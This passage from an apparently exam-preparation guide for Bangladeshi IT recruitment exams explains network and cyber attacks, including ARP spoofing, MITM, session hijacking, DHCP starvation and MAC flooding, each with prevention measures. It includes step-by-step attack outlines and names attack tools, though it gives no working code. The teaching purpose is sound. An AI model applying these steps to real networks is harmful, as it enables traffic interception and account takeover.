         |  direct                             |  (cache now says the gateway
         v                                     v   is at the attacker's MAC)
    Gateway 192.168.1.1                   Attacker 192.168.1.50
                                               |  reads / modifies
                                               v  then forwards on
                                          Gateway 192.168.1.1

    Why this launches a Man-in-the-Middle attack:
      ARP has NO authentication. A host accepts any ARP reply it receives,
      even one it never asked for. By poisoning both caches - the victim's and
      the gateway's - the attacker is placed in the middle of the conversation
      while both ends still believe they are talking directly to each other.
      Because the attacker forwards the traffic on, nothing appears broken.
    ```

    How it works
    - Step 1 — the attacker connects to the same LAN and identifies the victim and the gateway.
    - Step 2 — sends a forged ARP reply to the victim: "192.168.1.1 is at [attacker's MAC]".
    - Step 3 — sends a forged ARP reply to the gateway: "192.168.1.10 is at [attacker's MAC]".
    - Step 4 — both caches are poisoned. All traffic between victim and gateway now flows through the attacker.
    - Step 5 — the attacker enables IP forwarding, so packets still reach their destination and the victim notices nothing.

    Why it is the standard way to launch a MITM attack on a LAN
    - ARP has no authentication. Any host can send an unsolicited ARP reply and it will be believed. There is nothing to break — the protocol simply trusts.
    - It requires no credentials — only physical or wireless access to the same broadcast domain.
    - It is transparent — with IP forwarding enabled, connectivity is unaffected, so the user has no symptom to notice.
    - It captures ALL traffic, not just one application, because it operates below the IP layer.
    - It is bidirectional — poisoning both sides lets the attacker see and modify traffic in both directions.
    - Tools are freely available — Ettercap, arpspoof, Cain & Abel make it a few keystrokes.

    Prevention
    - Dynamic ARP Inspection with DHCP snooping, static ARP entries for critical hosts, port security, VLAN segmentation, and end-to-end encryption (HTTPS, SSH, VPN) so intercepted traffic is useless.

   The forged reply, drawn
   ![An attacker poisoning the ARP caches of a victim and a gateway so that traffic between them passes through the attacker's machine](images/arp-spoofing-gfg.png)

   *ARP spoofing is the standard way to get **into the middle**. Once both the victim and the gateway have poisoned caches, the attacker sits on the path in both directions and can read, change or drop anything that is not encrypted — which is exactly the position a man-in-the-middle attack needs. (Diagram: GeeksforGeeks, "ARP Spoofing".)*

### 17. Difference between spoofing and sniffing *[Combined 4 Banks Assistant Programmer 2020 CMPCT 1002 (ET: DU)], [Sonali and Developement Bank Senior Officer (IT) 03.11.2020]*

Answer:

    | Point | Sniffing | Spoofing |
    |---|---|---|
    | Definition | Capturing and reading network traffic | Impersonating another identity |
    | Attack type | Passive — only observes | Active — creates or alters data |
    | Data modification | None | Yes, packets are forged |
    | Goal | Steal information | Gain trust, redirect traffic, bypass controls |
    | Victim awareness | Almost never detected | May be detected when something behaves oddly |
    | Security goal breached | Confidentiality | Authentication and Integrity |
    | Tools | Wireshark, tcpdump, Ettercap | Ettercap, hping3, arpspoof |
    | Main defence | Encryption | Authentication, filtering, DAI, DNSSEC |
    | Examples | Capturing packets on open Wi-Fi; MAC flooding to force a switch to broadcast | IP spoofing, ARP spoofing, MAC spoofing, DNS spoofing, email spoofing |

    Relationship between the two
    - They are usually combined. On a switched network, sniffing alone captures very little, because the switch sends traffic only to the intended port.
    - So the attacker first SPOOFS (ARP spoofing or MAC flooding) to redirect traffic to themselves, and then SNIFFS the redirected traffic.
    - Spoofing is the means; sniffing is the objective.

### 18. (d) Explain the principle of man in the middle and session hijacking attack with appropriate diagrams. *[BPSC Assistant Programmer (CSE) 2019 CMPCT 1134-1136 (ET: N/A)]*

Answer:

    (a) Man-in-the-Middle attack
    - The attacker secretly positions themselves between two communicating parties, relaying and possibly altering the messages, while both believe they are talking directly to each other.

    ![A man-in-the-middle attack: the attacker sits between the two parties, intercepting every message, reading or changing it, and relaying it on, while both parties believe the channel is direct](images/mitm-attack-gfg.jpg)

    *The attack works because neither party ever verifies **who** is at the other end. That is exactly what a certificate, and the certificate warning your browser shows, is there to prevent. (Diagram: GeeksforGeeks, "Man in the Middle (MITM) Attack".)*

    Principle
    - The attack succeeds because there is no authentication of the endpoints. Neither party can verify who they are actually talking to.
    - Achieved by ARP spoofing, DNS spoofing, a rogue Wi-Fi access point, or SSL stripping.
    - Defence: end-to-end encryption with certificate validation (HTTPS/TLS), HSTS, VPN, DAI and DHCP snooping.

    (b) Session hijacking attack
    - The attacker takes over an ALREADY AUTHENTICATED session by stealing or predicting the session identifier, so no password is ever needed.

    ```
    SESSION HIJACKING

    1. User logs in with username + password
          User -------------------------------> Server

    2. Server issues a session cookie
          User <------- Set-Cookie: SID=ABC123 -- Server

    3. Attacker STEALS that cookie
          - by sniffing unencrypted HTTP traffic, or
          - through an XSS script that reads document.cookie, or
          - by predicting a weak, sequential session ID

    4. Attacker replays the cookie
          Attacker ----- Cookie: SID=ABC123 ---> Server
          Server sees a valid session and serves the USER's account.
          The password was never needed.

    DEFENCE  HTTPS everywhere; cookies marked Secure, HttpOnly and SameSite;
             long random session IDs; regenerate the ID at login; short
             idle timeouts; bind the session to the IP or user agent.
    ```

    Principle
    - HTTP is stateless, so after login the server identifies the user only by a session token. Whoever holds that token IS the user as far as the server is concerned.
    - How the token is obtained: packet sniffing on an unencrypted connection, XSS reading `document.cookie`, session fixation (forcing a known session ID on the victim), or predicting a weakly generated ID.

    Defence
    - Always use HTTPS, so the cookie cannot be sniffed.
    - Mark cookies HttpOnly (blocks JavaScript access, defeating XSS theft) and Secure (never sent over HTTP), with SameSite set.
    - Regenerate the session ID on login, which defeats session fixation.
    - Use long random session IDs, short timeouts, and re-authentication for sensitive actions.
    - Bind the session to the client IP or device fingerprint where practical.

    Difference between the two
    - MITM intercepts the CHANNEL and can read everything from the start. Session hijacking steals the CREDENTIAL TOKEN and impersonates the user afterwards, often without ever seeing the traffic again.

### 19. (b) What is DHCP Starvation Attack? Explain briefly. *[BPSC Assistant Programmer (CSE) 2019 CMPCT 1138 (ET: N/A)]*

Answer: DHCP starvation is a denial-of-service attack in which the attacker exhausts the DHCP server's entire pool of IP addresses, so no legitimate client can obtain one.

    How it works
    - The attacker sends a rapid flood of DHCPDISCOVER messages, each carrying a different randomly generated (spoofed) source MAC address.
    - The DHCP server treats every one as a genuine new client and reserves an address for it.
    - Within seconds the whole scope is leased to non-existent clients.
    - A real client requesting an address receives no offer and cannot join the network.

    Why it matters — what follows
    - Starvation is usually only stage one. Once the legitimate server cannot respond, the attacker starts a rogue DHCP server which answers clients with a valid IP but a malicious default gateway and DNS server.
    - All client traffic then flows through the attacker, establishing a Man-in-the-Middle position for sniffing, modification and DNS redirection.

    Prevention
    - DHCP snooping — only the port facing the legitimate DHCP server is trusted; offers from any other port are dropped.
    - Rate limiting DHCP messages on untrusted ports, which stops the flood itself.
    - Port security limiting MAC addresses per port.
    - 802.1X authentication so unauthorised devices cannot connect.

### 20. Briefly describe about DoS, IP address spoofing and Man-in-the-middle attacks. *[BPDB Assistant Engineer (CSE) 2018 CMPCT 1215 (ET: N/A)]*

Answer:

    (a) DoS — Denial of Service
    - Makes a service unavailable to legitimate users by exhausting bandwidth, CPU, memory or the connection table.
    - Methods: SYN flood, UDP flood, ICMP flood, Ping of Death, Slowloris.
    - DDoS is the distributed form using a botnet of thousands of machines, which is far harder to filter because traffic comes from everywhere.
    - Attacks availability. Mitigation: rate limiting, firewalls and IPS, DDoS scrubbing services, CDN, SYN cookies.

    (b) IP address spoofing
    - The attacker forges the source IP address in packet headers so the packet appears to come from a trusted or different host.
    - Uses: hiding the real origin during a DoS attack; bypassing IP-based access control lists; enabling amplification attacks, where a small spoofed request to a DNS or NTP server sends a large reply to the victim.
    - Limitation for the attacker: replies go to the spoofed address, not back to them, so spoofing suits one-way floods rather than interactive sessions.
    - Prevention: ingress and egress filtering (BCP 38) at the ISP, reverse path forwarding checks, and authentication that does not rely on source IP alone.

    (c) Man-in-the-Middle attack
    - The attacker secretly relays and possibly alters communication between two parties who believe they are talking directly.
    - Methods: ARP spoofing, DNS spoofing, rogue Wi-Fi access point, SSL stripping, session hijacking.
    - Impact: credential theft, transaction modification, malware injection.
    - Prevention: HTTPS/TLS with certificate validation, HSTS, VPN, Dynamic ARP Inspection, DHCP snooping, DNSSEC, and multi-factor authentication.

    - Relationship: IP spoofing is a TECHNIQUE that supports both of the others — it hides the source in a DoS flood and helps impersonate a trusted host in a MITM setup.

   Three attacks compared
   ![A man-in-the-middle attacker intercepting traffic between two hosts](images/mitm-attack-gfg.jpg)

   ***DoS** — flood a service until legitimate users cannot reach it. **IP spoofing** — forge the source address of packets so the traffic looks as if it came from a trusted host, hiding the attacker and defeating address-based filters. **MitM** — intercept and possibly alter traffic between two parties who believe they are talking directly. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

### 21. What is MAC Flood in Switch? How attacker gets benefitted from it? *[BTCL Assistant Manager (Technical) 2017 CMPCT 1255 (ET: N/A)]*

Answer: MAC flooding is an attack that overflows a switch's CAM (MAC address) table by sending thousands of frames with forged source MAC addresses, forcing the switch to abandon selective forwarding.

    How it works
    - A switch keeps a fixed-size table mapping MAC addresses to ports.
    - The attacker floods it with random source MACs until the table is full.
    - Legitimate mappings are evicted.
    - With no entry for a destination, the switch must flood every frame out of all ports — it behaves like a hub.

    How the attacker benefits
    - Traffic sniffing — the attacker now receives copies of frames intended for other hosts, and can capture unencrypted passwords, emails, FTP credentials and session cookies.
    - Session hijacking — captured session cookies allow the attacker to impersonate a logged-in user without a password.
    - Reconnaissance — seeing all LAN traffic reveals the network layout, servers, protocols in use and naming conventions, which guides the next stage of attack.
    - Man-in-the-Middle preparation — combined with ARP spoofing, this becomes full interception with the ability to modify traffic.
    - Denial of Service side effect — flooding every port degrades performance for everyone and can crash the switch.
    - Bypasses VLAN separation in some cases, if the switch fails open badly.

    Prevention
    - Port security — limit MAC addresses per port with a violation action of shutdown or restrict. This is the direct fix.
    - Sticky MAC binding, 802.1X authentication, VLAN segmentation, disabling unused ports, monitoring CAM table size, and encryption so that captured traffic is unreadable.

## Cyber Attack Overview & Classification (13)

   What DAI inspects
   ![ARP spoofing: forged ARP replies redirect a victim's traffic through the attacker](images/arp-spoofing-gfg.png)

   ***DHCP snooping** builds a trusted table of which IP address was legitimately handed to which MAC on which switch port. **Dynamic ARP Inspection** then checks every ARP packet arriving on an untrusted port against that table and drops any whose IP–MAC pair does not match. The forged reply never reaches the victim, so the cache is never poisoned. (Diagram: GeeksforGeeks, "ARP Spoofing".)*

### 1. Why is a Zero-Day Attack dangerous for ICB? Mention two reasons. *[ICB Securities Trading Company Limited Assistant Programmer 27.06.2026 debug it (ET: N/A)]*

Answer: A **zero-day attack** exploits a software vulnerability that the vendor **does not yet know about**, so **no patch exists** on the day the attack happens. The name comes from the vendor having had "zero days" to fix it.

Reason 1 — no defence is ready, so the attack is invisible
- Signature-based antivirus, IDS/IPS and firewalls work by matching **known** patterns. A zero-day has no signature yet, so these controls let it pass without raising an alarm.
- ICB cannot patch, because no patch exists. Nor can it simply block the traffic, because nobody yet knows what to block.
- The result is a **free window** between the first exploit and the vendor's fix. For a financial institution that window is the most dangerous period possible, because the intrusion is usually discovered only after the damage.

Reason 2 — the business impact at ICB is immediate and severe
- ICB's trading platform handles **live buy and sell orders** and client financial data. A successful zero-day could steal confidential trading information, tamper with or front-run transactions, or take the system offline **during market hours**, when every minute has a price.
- The consequences are direct **monetary loss**, **regulatory trouble** with the Bangladesh Securities and Exchange Commission, and **loss of client confidence**, which is the hardest of the three to recover.

Further reasons, if more are wanted
- **Nothing in the logs looks wrong.** Because the technique is new, there is no rule that flags it, and detection often comes weeks later.
- **High value on the black market.** Zero-days against financial systems are bought and used by well-funded, organised attackers, not casual ones.
- **The patch itself takes time.** Even after the vendor is told, developing, testing and deploying a fix across a production trading system takes days or weeks.

What reduces the risk, since it cannot be eliminated
- **Defence in depth** — network segmentation and least privilege, so one compromised machine does not reach the trading core.
- **Behaviour-based detection (EDR/UEBA)** rather than signatures alone, because unusual *behaviour* can be spotted even when the exploit is unknown.
- **Virtual patching** at a WAF or IPS to block the exploit path while waiting for the real patch.
- **Tested backups and an incident-response plan**, so recovery does not have to be invented under pressure.
- Fast patching once a fix is released, and continuous monitoring of vendor advisories.

Points to note
- The one-line answer: **no patch exists and no signature exists, so the usual defences do not apply — and ICB's systems handle live money.**

### 2. Let you procure a microfinance application and host it in your office's data centre. What kind of cyber-security threats should you be aware of and what steps would you take to mitigate the threats? *[Combined Bank Senior Officer (IT) 17.05.2024 CMPCT 332 (ET: BIBM)]*

Answer:

   (a) Threats to be aware of

   Application layer
   - SQL injection, cross-site scripting (XSS), broken authentication, insecure direct object reference, and business logic flaws — the OWASP Top 10.
   - Vulnerabilities inherited from third-party libraries in the procured software.

   Network layer
   - DDoS attacks making the service unavailable to borrowers.
   - Man-in-the-middle interception of transaction data.
   - Unauthorised access through open ports or default credentials.

   Data
   - Breach of customer PII and financial records — a microfinance system holds NID, mobile number, income and loan data.
   - Data loss from ransomware or hardware failure.

   Insider and access
   - Privilege abuse by staff, shared accounts, orphaned accounts of departed employees.

   Supply chain
   - Backdoors or hard-coded credentials in the vendor's code; the vendor's own remote-support access.

   Physical and infrastructure
   - Unauthorised data centre access, power and cooling failure, no disaster recovery.

   (b) Mitigation steps

   Before procurement
   - Security assessment of the vendor, source code escrow, contractual security obligations, and a right-to-audit clause.
   - Independent penetration test and code review before go-live.

   Application
   - Fix all findings from the pen test, enforce input validation and parameterised queries, secure session management, and encrypt sensitive fields at rest.
   - Keep a patching agreement with the vendor and a defined SLA for security fixes.

   Network and infrastructure
   - Place the application behind a WAF and a next-generation firewall, in a DMZ separated from the internal LAN.
   - Network segmentation — application, database and management on different VLANs.
   - IDS/IPS, DDoS protection, and TLS for all traffic.
   - Disable unused ports and services; change every default credential.

   Access control
   - Least privilege and role-based access, MFA for all administrative access, no shared accounts, and quarterly access review.
   - Privileged access management with session recording.

   Data protection
   - Encryption at rest and in transit, secure key management, data masking in test environments, and a defined retention and disposal policy.

   Monitoring and response
   - Centralised logging into a SIEM, 24/7 alerting, and a written incident response plan that has been rehearsed.

   Backup and continuity
   - 3-2-1 backup rule with tested restores, offline/immutable copies against ransomware, and a DR site with defined RTO and RPO.

   Governance
   - Comply with the Bangladesh Bank ICT Security Guideline, run regular VAPT, and provide staff security awareness training.

### 3. What is meant by Encryption and Decryption? What is Cyber security? Write down the top 10 cyber attack. *[Combined Bank Assistant Maintenance Engineer/ Assistant Hardware Engineer 23.11.2023 CMPCT 557 (ET: BIBM)]*

Answer:

    (a) Encryption and Decryption
    - Encryption converts readable data (plaintext) into an unreadable form (ciphertext) using an algorithm and a key, so that anyone intercepting it cannot understand it.
    - Decryption is the reverse — converting ciphertext back to plaintext using the correct key.

    ```
    Plaintext --[Encryption algorithm + Key]--> Ciphertext
    Ciphertext --[Decryption algorithm + Key]--> Plaintext
    ```

    - Symmetric encryption — the SAME key encrypts and decrypts. Fast, suitable for bulk data. Examples: AES, DES, 3DES. Problem: securely sharing the key.
    - Asymmetric encryption — a PUBLIC key encrypts and a PRIVATE key decrypts. Solves key distribution but is slow. Examples: RSA, ECC.
    - In practice both are combined: asymmetric encryption exchanges a symmetric session key, then symmetric encryption carries the actual data. This is exactly how HTTPS works.

    (b) Cyber security
    - Protecting systems, networks and data from digital attack, damage and unauthorised access, with the goals of Confidentiality, Integrity and Availability.

    (c) Top 10 cyber attacks
    - Phishing, Malware, Ransomware, DoS/DDoS, Man-in-the-Middle, SQL Injection, Cross-Site Scripting (XSS), Password attack (brute force, credential stuffing), Zero-day exploit, Insider threat.

### 4. Difference between active and passive atack. *[BEPZA Programmer 03.11.2023 CMPCT 562 (ET: N/A)]*

Answer:

    | Point | Passive Attack | Active Attack |
    |---|---|---|
    | Objective | Obtain information only | Alter data or disrupt operation |
    | Effect on data | Data is NOT modified | Data IS modified, created or destroyed |
    | Effect on system | System keeps working normally | System operation is affected |
    | Detection | Very hard — nothing changes | Comparatively easy — the change is visible |
    | Prevention vs detection | Prevention is the priority (encryption) | Detection and recovery are the priority |
    | Security goal violated | Confidentiality | Integrity and Availability |
    | Types | Eavesdropping / traffic sniffing, traffic analysis | Masquerade, replay, message modification, DoS |
    | Countermeasure | Encryption — the attacker sees only ciphertext | Digital signatures, hashing, MAC, IDS, firewalls |
    | Example | Capturing packets on an open Wi-Fi network | Changing the account number in a fund transfer |

    - Key insight: passive attacks are hard to DETECT but easy to PREVENT with encryption. Active attacks are hard to PREVENT but easier to DETECT with integrity checks. Security design therefore uses encryption against the first and hashing plus monitoring against the second.

   Active against passive
   ![An active attack, in which the attacker modifies or injects traffic and so alters the data or the system](images/active-attack-gfg.png)

   *An **active** attack changes something — modification, masquerade, replay, denial of service. It is hard to prevent but easy to detect, because the system's behaviour changes. (Diagram: GeeksforGeeks, "Active and Passive attacks".)*

   ![A passive attack, in which the attacker only listens to the traffic without altering it](images/passive-attack-gfg.png)

   *A **passive** attack only listens — eavesdropping, traffic analysis. Nothing changes, so it is almost impossible to detect; the defence is prevention by encryption rather than detection. (Diagram: GeeksforGeeks, "Active and Passive attacks".)*

### 5. Write down the 10 most Cyber attacks. Difference among Black Hat hacker, Grey hat hacker and white hat hacker. *[Sonali & Janata Bank Officer (IT) 14.10.2023 CMPCT 526 (ET: MIST)]*

Answer:

   (a) Ten most common cyber attacks
   - Phishing — impersonating a trusted party to steal credentials.
   - Malware — virus, worm, trojan, spyware installed to damage or spy.
   - Ransomware — encrypts the victim's data and demands payment.
   - DoS / DDoS — floods a service to make it unavailable.
   - Man-in-the-Middle — intercepts communication between two parties.
   - SQL Injection — inserts malicious SQL into an input field to read or destroy the database.
   - Cross-Site Scripting (XSS) — injects script into a web page that runs in other users' browsers.
   - Password attack — brute force, dictionary attack, credential stuffing.
   - Zero-day exploit — attacks a vulnerability before a patch exists.
   - Social engineering / insider threat — manipulating people, or abuse by a trusted employee.

   Also commonly listed: DNS spoofing, ARP poisoning, session hijacking, drive-by download, cryptojacking, and supply chain attacks.

   (b) Types of hacker

   | Point | White Hat | Grey Hat | Black Hat |
   |---|---|---|---|
   | Intent | Ethical — improve security | Mixed, usually curiosity | Malicious — personal gain or damage |
   | Permission | Has explicit written authorisation | No permission | No permission |
   | Legality | Fully legal | Illegal, though often not malicious | Illegal |
   | What they do with findings | Report to the owner and help fix | Disclose publicly, or ask for a fee | Exploit, sell or extort |
   | Also called | Ethical hacker, penetration tester | — | Cracker, attacker |
   | Example | A hired pentester testing a bank's app | Someone who finds a flaw uninvited and then tells the company | A criminal stealing card data to sell |

   - Other categories sometimes asked: script kiddie (uses others' tools without understanding), hacktivist (politically motivated), state-sponsored hacker, and blue team (defenders) versus red team (attack simulators).

### 6. What is Cyber Security? Write down the top 10 cyber attack. Discuss about Ransomware and DDoS attack. *[Combined Bank Senior Officer (IT) 13.10.2023 CMPCT 512 (ET: MIST)]*

Answer:

    (a) Cyber security
    - The practice of protecting computers, networks, programs and data from unauthorised access, attack, damage and disruption.
    - Its three goals are the CIA triad: Confidentiality (only authorised people see the data), Integrity (data is not altered), Availability (systems work when needed).
    - Domains: network security, application security, information security, operational security, disaster recovery and end-user education.

    (b) Top 10 cyber attacks
    - Phishing, Malware, Ransomware, DoS/DDoS, Man-in-the-Middle, SQL Injection, Cross-Site Scripting, Password attack, Zero-day exploit, Insider threat / social engineering.

    (c) Ransomware
    - Malware that encrypts the victim's files and demands a ransom, usually in cryptocurrency, for the decryption key.
    - How it spreads — phishing email attachments, malicious links, exploiting unpatched vulnerabilities, compromised RDP with weak passwords, and drive-by downloads.
    - Stages — infection → establish persistence → spread laterally across the network → often exfiltrate data first → encrypt files → display the ransom note.
    - Double extortion is now standard: attackers steal the data before encrypting, then threaten to publish it even if backups exist.
    - Examples — WannaCry (2017), Petya/NotPetya, Ryuk, LockBit.
    - Prevention — regular OFFLINE and immutable backups with tested restores, prompt patching, email filtering, endpoint detection and response, network segmentation to limit spread, least privilege, disabling unnecessary RDP, and staff awareness.
    - Response — isolate infected machines immediately, do not pay (payment funds further crime and does not guarantee recovery), restore from clean backups, and report to the authorities.

    (d) DDoS attack
    - A Distributed Denial of Service attack floods a target from thousands of compromised machines (a botnet) so that legitimate users cannot reach the service.
    - Types — volumetric (UDP flood, DNS amplification), protocol (SYN flood), and application layer (HTTP flood, Slowloris).
    - Motives — extortion, competitive sabotage, hacktivism, or as a distraction while another attack is carried out.
    - Mitigation — DDoS scrubbing services, CDN, rate limiting, SYN cookies, anycast distribution, over-provisioned bandwidth, and a pre-agreed response plan with the ISP.

    - Contrast worth stating: ransomware attacks INTEGRITY and CONFIDENTIALITY (data is encrypted and stolen); DDoS attacks AVAILABILITY only (data is untouched, but nobody can reach it).

   The DDoS half of the question
   ![A botnet of infected computers directed by an attacker to flood a victim server simultaneously](images/ddos-botnet-gfg.png)

   ***Ransomware** encrypts the victim's files and demands payment for the key; the defence is offline, tested backups, patching, email filtering and network segmentation — never paying. **DDoS** floods the service from a botnet; the defence is upstream scrubbing, rate limiting, a CDN, anycast and a traffic baseline that lets you tell a flood from a busy day. (Diagram: GeeksforGeeks, "Botnet in Computer Networks".)*

### 7. Write down the difference between Active and Passive attack. *[Microcredit Regulatory Authority (MRA) Assistant Maintenance Engineer 2022 CMPCT 719 (ET: N/A)]*

Answer:

    | Point | Active Attack | Passive Attack |
    |---|---|---|
    | Goal | Modify data or disrupt service | Observe and collect information only |
    | Data modification | Yes | No |
    | System impact | Operation is disturbed | Operation continues normally |
    | Victim awareness | Usually becomes aware eventually | Usually never becomes aware |
    | Detection | Easier — changes are visible | Very difficult — nothing changes |
    | Prevention | Difficult | Easier — encryption defeats it |
    | Security goal breached | Integrity and Availability | Confidentiality |
    | Main defence | Digital signature, hashing, IDS, firewall | Encryption |
    | Examples | Masquerade, replay attack, message modification, DoS, session hijacking | Eavesdropping, packet sniffing, traffic analysis |

    Sub-types of each

    Active
    - Masquerade — pretending to be another entity.
    - Replay — capturing a valid message and re-sending it later.
    - Modification — altering a message in transit.
    - Denial of Service — blocking legitimate access.

    Passive
    - Release of message contents — reading the actual data.
    - Traffic analysis — even with encrypted content, observing who talks to whom, how often and how much, which can reveal a great deal.

    - Design principle: focus on PREVENTING passive attacks with encryption, and on DETECTING and RECOVERING from active attacks with integrity checks and monitoring.

   Why unauthenticated key exchange fails
   ![A man-in-the-middle attack in which the attacker intercepts and relays the traffic between two parties](images/mitm-attack-gfg.jpg)

   *Diffie–Hellman agrees a shared secret over an open channel but **does not authenticate who is at the other end** — which is exactly the hole. The attacker completes one exchange with Alice and a second, different one with Bob, ending up with two shared keys and sitting in the middle, decrypting and re-encrypting every message. The fix is to authenticate the exchange: sign the DH values with a certificate, or use an authenticated variant such as station-to-station. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

   The two families
   ![An active attack altering the data stream between sender and receiver](images/active-attack-gfg.png)

   ***Active** — the attacker interferes: modifies messages, impersonates a party, replays an old message, or denies service. Detectable, hard to prevent. **Passive** — the attacker only observes: reads the contents or analyses the pattern of traffic. Undetectable, but preventable with encryption. (Diagram: GeeksforGeeks, "Active and Passive attacks".)*

### 8. Which security attacks (given) occur on client side or server side? *[Microcredit Regulatory Authority Assistant Maintenance Engineer 2020 CMPCT 1033 (ET: BUET)]*

Answer: The specific list was not printed with the question, so the standard classification is given.

    Client-side attacks — execute in the user's browser or on the user's machine

    | Attack | How it targets the client |
    |---|---|
    | Cross-Site Scripting (XSS) | Malicious script runs in the victim's browser |
    | Cross-Site Request Forgery (CSRF) | The victim's browser is tricked into sending an authenticated request |
    | Clickjacking | An invisible frame captures the victim's clicks |
    | Drive-by download | Malware installs when a page is merely visited |
    | Phishing | The user is deceived into giving up credentials |
    | Session hijacking (cookie theft) | A stolen cookie is used from the attacker's browser |
    | Malicious browser extension | Runs with the user's privileges |

    Server-side attacks — execute on the web or database server

    | Attack | How it targets the server |
    |---|---|
    | SQL Injection | Malicious SQL runs against the server's database |
    | Command Injection | OS commands run on the server |
    | Remote Code Execution | Attacker's code runs on the server |
    | File inclusion (LFI / RFI) | The server reads or executes an unintended file |
    | Directory traversal | Files outside the web root are read from the server |
    | Server-Side Request Forgery (SSRF) | The server is made to send requests on the attacker's behalf |
    | Buffer overflow | Server memory is corrupted to run injected code |

    Attacks affecting both or the network in between
    - Man-in-the-Middle, DoS/DDoS, DNS spoofing, ARP spoofing, brute-force login attempts.

    Rule for deciding
    - Ask WHERE THE MALICIOUS CODE EXECUTES. If it runs in the victim's browser, it is client-side; if it runs on the server, it is server-side. XSS is client-side even though the payload is stored on the server, because it executes in another user's browser.

### 9. Write down ten name of different attack through internet. *[Sonali & Janata Bank Officer (IT/ICT) 2019 CMPCT 1105-1106 (ET: AUST)]*, *[Probashi Kallyan Bank Programmer 2019 CMPCT 1158 (ET: AUST)]*

Answer: Ten common internet-based attacks:

    - Phishing — impersonating a trusted party by email or SMS to steal credentials.
    - Malware — virus, worm, trojan or spyware installed to damage or spy on a system.
    - Ransomware — encrypts the victim's files and demands payment for the key.
    - DoS / DDoS — floods a service so legitimate users cannot reach it.
    - Man-in-the-Middle (MITM) — intercepts and possibly alters communication between two parties.
    - SQL Injection — inserts malicious SQL into an input field to read or destroy a database.
    - Cross-Site Scripting (XSS) — injects script into a web page that runs in other users' browsers.
    - Password attack — brute force, dictionary attack or credential stuffing to guess or reuse passwords.
    - DNS spoofing / pharming — poisons DNS so a correctly typed address leads to a fake site.
    - Zero-day exploit — attacks a vulnerability before any patch exists.

    Others worth naming
    - Session hijacking, ARP spoofing, drive-by download, cryptojacking, supply chain attack, social engineering, insider threat, and botnet recruitment.

### 10. Write down the name of different attack through internet. *[Combined Bank (HBFC and BKB) Assistant Programmer 2018 CMPCT 1162 (ET: N/A)]*, *[Bangladesh Development Bank Senior Officer (IT) 2017 CMPCT 1219 (ET: N/A)]*

Answer: Internet attacks are easiest to learn when grouped by **what the attacker targets** — the person, the machine, the network, the application, or the credentials.

    1. Social engineering attacks — the target is the **person**
    - **Phishing** — a mass fake email or SMS leading to a fake login page.
    - **Spear phishing** — the same, but researched and aimed at one named individual.
    - **Whaling** — spear phishing aimed at a senior executive.
    - **Smishing** (by SMS) and **vishing** (by phone call).
    - **Pretexting** — inventing a believable story ("I am from IT support") to extract information.
    - **Baiting** — leaving an infected USB drive where a curious person will find it.
    - **Business email compromise** — impersonating a director to order a fraudulent payment.

    2. Malware attacks — the target is the **machine**
    - **Virus** (attaches to a file), **worm** (spreads by itself over the network), **trojan horse** (disguised as useful software).
    - **Ransomware** — encrypts the victim's data and demands payment.
    - **Spyware**, **adware**, **keylogger** — silent observation and theft.
    - **Rootkit** — hides deep in the OS so the infection cannot be seen.
    - **Botnet** — the machine is quietly enrolled in an attacker's army.
    - **Cryptojacking** — the machine's CPU is stolen to mine cryptocurrency.

    3. Network attacks — the target is the **traffic**
    - **DoS** and **DDoS** — flood the service until real users cannot reach it.
    - **Man-in-the-Middle** — sit between two parties and read or alter everything.
    - **ARP spoofing**, **DNS spoofing / cache poisoning**, **IP spoofing**, **MAC flooding**.
    - **Packet sniffing** — read unencrypted traffic off the wire.
    - **Session hijacking** — steal the session cookie and become the logged-in user.
    - **DHCP starvation** and the **rogue DHCP server** that follows it.
    - **Evil twin / rogue access point** — a fake Wi-Fi hotspot.

    4. Web application attacks — the target is the **application**
    - **SQL injection** — inject SQL through an input field and read or change the database.
    - **Cross-Site Scripting (XSS)** — inject JavaScript that runs in another user's browser.
    - **Cross-Site Request Forgery (CSRF)** — make a logged-in user's browser send an action they never intended.
    - **Directory traversal**, **file inclusion**, **command injection**, **insecure file upload**.
    - **Clickjacking** — hide a real button under a decoy.

    5. Password and access attacks — the target is the **credential**
    - **Brute force** (try everything), **dictionary attack** (try likely words), **rainbow table** (reverse unsalted hashes).
    - **Credential stuffing** — reuse username/password pairs leaked from another site.
    - **Privilege escalation** — turn a normal account into an administrator.

    6. Advanced and other
    - **Zero-day exploit** — uses a flaw the vendor does not yet know about, so no patch exists.
    - **Supply chain attack** — compromise a trusted vendor or library to reach its customers.
    - **Advanced Persistent Threat (APT)** — a long, quiet, well-funded intrusion.
    - **Insider threat**, **drive-by download**, **buffer overflow**.

    Points to note
    - The pattern behind the list: technical defences have improved a great deal, so attackers increasingly go after the **two weakest links — people and misconfiguration.**
    - If the question asks for only a few, give one from each group with a one-line explanation. Naming ten attacks without explaining any scores less than naming four and explaining them.

   Both attacks at once
   ![Man-in-the-middle: the attacker relays traffic between two parties while reading or modifying it](images/mitm-attack-gfg.jpg)

   *A **DoS** attack makes a service unavailable by exhausting its bandwidth, connections or CPU — SYN flood, UDP flood, HTTP flood. A **man-in-the-middle** attack keeps the service running but steals or changes what passes through it. DoS attacks confidentiality not at all and availability completely; MitM is the reverse. (Diagram: GeeksforGeeks, "Man in the Middle Attack".)*

### 11. Write some name of cyber attack. *[Bangladesh Hi-Tech Park Authority (BHTPA) Assistant Programmer 01.10.2019 (ET: BUET)]*

Answer: A `cyber attack` is a deliberate attempt to break into, damage or disrupt a computer, a network or the data on it. Every attack targets at least one part of the **CIA triad**: it tries to steal data (`confidentiality`), change data (`integrity`) or stop a service from working (`availability`).

![Major cyber attacks with a one-line description of each: malware damages the system, phishing steals information with fake messages, ransomware locks data for money, DDoS floods with traffic, SQL injection misuses database commands, zero-day exploits an unknown weakness](images/cyber-attacks-types-gfg.webp)

*Six of the most common cyber attacks and what each one does.*

Some names of cyber attacks

| Attack | What the attacker does |
|---|---|
| `Malware` attack | Installs harmful software on the victim's machine — virus, worm, trojan, spyware |
| `Ransomware` | A kind of malware that encrypts the victim's files and demands money for the key |
| `Phishing` | Sends a fake email, SMS or website that looks real, so the victim gives away a password or card number |
| `DoS` (Denial of Service) | Floods one server with traffic until real users cannot reach it |
| `DDoS` (Distributed DoS) | The same flood, but sent from thousands of hacked computers (a botnet) at once |
| `Man-in-the-Middle` (MITM) | Secretly sits between two parties, reading or changing their messages |
| `SQL Injection` | Types SQL code into a website's input box so the database leaks or changes data |
